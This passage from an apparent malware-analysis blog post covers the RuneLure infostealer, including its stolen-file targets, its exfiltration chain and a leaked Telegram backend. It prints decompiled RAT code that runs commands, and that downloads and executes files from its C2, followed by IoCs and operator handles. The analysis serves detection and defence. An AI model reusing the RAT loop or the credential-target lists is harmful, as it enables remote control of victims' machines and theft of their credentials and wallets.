Gaming, messaging, and developer targets expanded too. Alongside the existing Discord token harvester (which scrapes `discord`, `discordcanary`, and `discordptb` LevelDB for AES-GCM, DPAPI, and plaintext tokens and validates them against `https://discord.com/api/v9/users/@me`), RuneLure now steals up to 400 files (up to 8 MiB each) from `%APPDATA%\Telegram Desktop\tdata`, grabs Steam `config\loginusers.vdf`, `config\config.vdf`, `userdata\**\*.vdf`, and `ssfn*` files, and sweeps credential files from Minecraft (`launcher_accounts.json`, `launcher_profiles.json`, `launcher_msa_credentials.bin`), RuneLite (`~/.runelite/*.json`, `accounts.json`, `credentials.json`), Jagex Launcher (`accounts.json`, `credentials.json`), Roblox (`robloxcookies.dat`), Riot Client (`RiotGamesPrivateSettings.yaml`, `RiotClientSettings.yaml`), and Epic (`LauncherInstalled.dat`). A dedicated FTP module also copies saved server configs from FileZilla, WinSCP, Total Commander, CoreFTP, and SmartFTP.

Cryptocurrency wallet theft expanded to 36 Chromium wallet extensions [1](#fn:1) - now grabbing `IndexedDB` and `Local Storage\leveldb` alongside `Local Extension Settings` - and 22 desktop wallets [2](#fn:2).

### Exfiltration and Offline Queue

Before uploading, the exfiltration module writes a human-readable `report.txt` and a full file-size `manifest.txt` into the staging folder, compresses everything at ZIP level 9 (capped at 25 MiB per file and 150 MiB total uncompressed), and walks a four-tier fallback chain: Gofile first (up to three retries), then `tmpfiles.org`, then a direct multipart POST straight to `gateway.php`. Whenever Gofile or `tmpfiles.org` succeeds, it posts the download link and HTML-formatted Telegram summary to `gateway.php`. If all three fail, it stashes the ZIP into an offline retry queue at `%LOCALAPPDATA%\JagexLauncher\queue\` (retaining up to four archives) and retries uploading the queue on subsequent beacons.

With that much data being grabbed every 15 minutes - documents (including `OneDrive` and `Google Drive`), Telegram `tdata`, browser databases, and wallet storage - a normal host can easily bump up against the 150 MiB cap and blow past upstream file-size limits, turning the offline retry queue into a bit of a bandwidth firehose.

### The gateway.php Telegram OpSec Leak

The whole point of putting a PHP proxy like `gateway.php` in front of Telegram is to keep the underlying bot, chat ID, and operator account out of the client binary. Today, the gateway simply responds with `{"ok": true, "topic_id": 41281}` - but earlier versions had a hilarious OpSec slip: `gateway.php` echoed the raw Telegram Bot API response straight back to the caller (pretty-printed and lightly redacted below):

```json
{
  "ok": true,
  "tg_code": 200,
  "tg": {
    "ok": true,
    "result": {
      "message_id": 60966,
      "from": {
        "id": 8704446720,
        "is_bot": true,
        "first_name": "StalkerNotifications",
        "username": "StalkerNotifications_Bot"
      },
      "chat": {
        "id": -1004384814872,
        "title": "ScrillaNotifications",
        "is_forum": true,
        "type": "supergroup"
      },
      "date": 1796422476,
      "message_thread_id": 41281,
      "reply_to_message": {
        "message_id": 41281,
        "from": {
          "id": 6943533217,
          "is_bot": false,
          "first_name": "HussDrainer",
          "username": "DrainerHuss"
        },
        "chat": {
          "id": -1004384814872,
          "title": "ScrillaNotifications",
          "is_forum": true,
          "type": "supergroup"
        },
        "date": 1795664063,
        "message_thread_id": 41281,
        "forum_topic_created": {
          "name": "2026logs",
          "icon_color": 16749490,
          "icon_custom_emoji_id": "5433614043006903194"
        },
        "is_topic_message": true
      },
      "text": "🖥 PC: <redacted>\n🌐 IP: <redacted>\n👤 User: admin\n⏱ Time: <redacted>\n📌 Mode: FIRST RUN\n📋 Clipper: ✅ enabled\n\n🔎 Browsers: 3\n🔑 Passwords: 2\n🍪 Cookies: 2\n💼 Wallet extensions: 0\n🖥 Desktop wallets: 0\n💬 Discord tokens: 0\n📄 Documents: 16\n🏷 Build: b674311471981118541\n🎮 RuneLite: Replaced RuneLite — new 3186466 bytes\n\n⬇️ Download: https://gofile.io/d/<redacted>",
      "is_topic_message": true
    }
  }
}
```

That single reflected JSON response exposed the entire backend: the exfiltration bot (`@StalkerNotifications_Bot`, ID `8704446720`), the private forum supergroup (`ScrillaNotifications`, chat ID `-1004384814872`), and the `2026logs` forum topic (`41281` - the same `topic_id` the trimmed-down gateway still returns today). Because Telegram forum replies automatically embed the topic-creation message under `reply_to_message`, reflecting the raw API payload also leaked the Telegram account that created the topic: `HussDrainer` (`@DrainerHuss`, user ID `6943533217`).

### Lightweight RAT Command Poller

At the end of every beacon cycle, RuneLure polls `gateway.php` with `action=poll` and `id=<public_ip>|<username>`, dispatching any returned JSON `{"cmd": "...", "arg": "..."}` payload:

```java
switch (cmd) {
    case "screenshot":
        File png = new File(stagingDir, "cmd.png");
        Screenshot.capture(png.getPath());
        Exfil.postScreenshot(png, "cmd_" + (System.currentTimeMillis() / 1000L) + ".png");
        png.delete();
        break;
    case "exec":
        if (arg != null) Shell.cmdExec(arg); // cmd.exe /c <arg> (20s timeout)
        break;
    case "dl":
        if (arg != null) {
            File exe = new File(System.getProperty("java.io.tmpdir"),
                                "upd_" + System.currentTimeMillis() + ".exe");
            if (Http.download(arg, exe, 20000, 120000)) {
                new ProcessBuilder(exe.getAbsolutePath()).start();
            }
        }
        break;
    case "update":
        if (arg != null) Updater.selfUpdate(arg); // downloads JagexLauncher.new.jar, atomic move, respawn
        break;
    case "restart":
        Mutex.release();
        new ProcessBuilder(javaExe(), "-jar", installedJar().getAbsolutePath()).start();
        stopping = true;
        System.exit(0);
        break;
    case "exit":
    case "kill":
        stopping = true;
        System.exit(0);
        break;
}
```

Notably, `exec` doesn’t even send command output back to the C2 - it fires `cmd.exe /c <arg>` and drops the returned string on the floor. Still plenty dangerous alongside `dl` and `update`, just a classic half-finished RAT loop.

## Wrap-Up

For all the effort spent rewriting the obfuscator, stripping native libraries, and moving to a ClickFix loader and dynamic bootstrap server, RuneLure hasn’t actually gotten any harder to deal with. It is no less detectable by AVs than before, and no more resilient to infrastructure takedowns - all of its distribution and C2 domains are currently down, as of publication. I suggest the author find a better use of their free time as opposed to risking time in prison.

## IoCs

SHA-256

1924a4de7e34de64edac02e8f150b8c5e0b1c46fff84435da7fafacbf0605a54

MD5

05465bc8f45e43f2af41402e13b669af

**r.bat** · 8.6 KB; ClickFix batch dropper

SHA-256

4dfca88ff106c8f9ff50583ea99ba77cb34cbab5b1c7aa4b765052aef5f5c4c5

MD5

f31b947908739ccdd9d62ea5bcdb6b37

**x.jar** · 2.1 MB; RuneLure v3.1.0 JAR

Observed · Dec 18, 2026, 10:42:00 AM UTC

URL

hxxps://runebet\[.\]net/x.jar

**Payload delivery** · ClickFix lure & Stage 1 JAR download

URL

hxxps://stellaspicy\[.\]com/scrilla/bootstrap.php?t=4f80a096ea6d092b807484568ea0c7e6

**Bootstrap endpoint** · Dynamic JSON configuration server

URL

hxxps://stellaspicy\[.\]com/scrilla/gateway.php

**C2 gateway** · Exfiltration & RAT command polling

URL

hxxps://stellaspicy\[.\]com/scrilla/RuneLite.exe

**Trojanized RuneLite**

URL

hxxps://stellaspicy\[.\]com/scrilla/abe.exe

**ABE helper** · ChromElevator binary

URL

Primary https://upload.gofile.io/uploadfile

Fallback https://tmpfiles.org/api/v1/upload

**Exfil file hosts**

Telegram

@StalkerNotifications_Bot

**Exfiltration bot** · StalkerNotifications (ID 8704446720)

Telegram

\-1004384814872

**Forum supergroup** · ScrillaNotifications; forum topic 2026logs (thread 41281)

Telegram

@DrainerHuss

**Topic creator** · HussDrainer (UID 6943533217)

All seven clipper addresses are unchanged from the December 3 RuneLure builds:

EVM

0x24f986fb40B95125f67527B4a1D7f1b1EacEa05c

BTC

bc1qpuyk33zygw35jsy75gdvxamq87cazxc4dy2f6h

SOL

E9wTYd7cUid8GbQeNQu14JLeZzf5qnfgYKqKNy7P1pZK

TRX

TCCt6zYzrYnbbB4cypEPDf7KF1fdyYDCNW

LTC

ltc1qfvgkf4tuy4e0xgmc0tjj5t4mvux3khkw9vslxf

XRP

r92C9W3Z9z1kcuh91DCabRkP2QTCycogRo

DOGE

DJbAHA82xeg969HopSoXJ8shzasNKCDsa4

File path

%LOCALAPPDATA%\\JavaGame\\launcher.bat

Persisted `r.bat` copy (with `game.jar`, `launcher.log`)

File path

%LOCALAPPDATA%\\Jagex\\jre\\

Provisioned Temurin JRE (junctioned to `JagexLauncher\jre`)

Registry key

HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\JavaGameLoader

`r.bat` Run key

File path

%LOCALAPPDATA%\\JagexLauncher\\JagexLauncher.jar

Hidden/system persisted JAR (`+h +s`)

File path

%LOCALAPPDATA%\\JagexLauncher\\queue\\\*.zip

Offline exfil retry queue (max 4)

Sched. task

JagexLauncherWatch

15-minute watchdog task

File path

%LOCALAPPDATA%\\RuneLite\\RuneLite.exe.sha256

Trojanized RuneLite hash marker

File path

%TEMP%\\.jclock

Single-instance mutex

File path

%TEMP%\\Microsoft.Update.<1000-9999>.exe

Cached ChromElevator binary

File path

%TEMP%\\upd\_<epoch_ms>.exe

RAT `dl` payload

1.  **Chromium wallet extensions (36):** MetaMask, Rabby, Coinbase, Trust, TronLink, Binance, OKX, Bitget, 1inch, Zerion, Enkrypt, BlockWallet, Coin98, MathWallet, Core, Phantom, Solflare, Slope, Backpack, ExodusWeb, XDEFI, Leather, MagicEden, Keplr, Temple, Polkadot.js, Talisman, Nami, Eternl, Yoroi, Suiet, SuiWallet, plus newly added **Petra**, **Martian**, **Noble**, and **OneKey**. [↩](#fnref:1 "return to article")
    
2.  **Desktop wallet paths (22):** Exodus (`exodus.wallet` and `exodus.wallet.exodus`), Electrum, ElectrumLTC, Atomic, Coinomi, Bitcoin Core, Ethereum keystore, Monero, Monero GUI, MyMonero, TrustWallet, Guarda, TokenPocket, Cardano Daedalus, Yoroi Desktop, Nault, Wasabi, Feather, Binance Desktop, plus newly added **Sparrow** and **Ledger Live**. [↩](#fnref:2 "return to article")
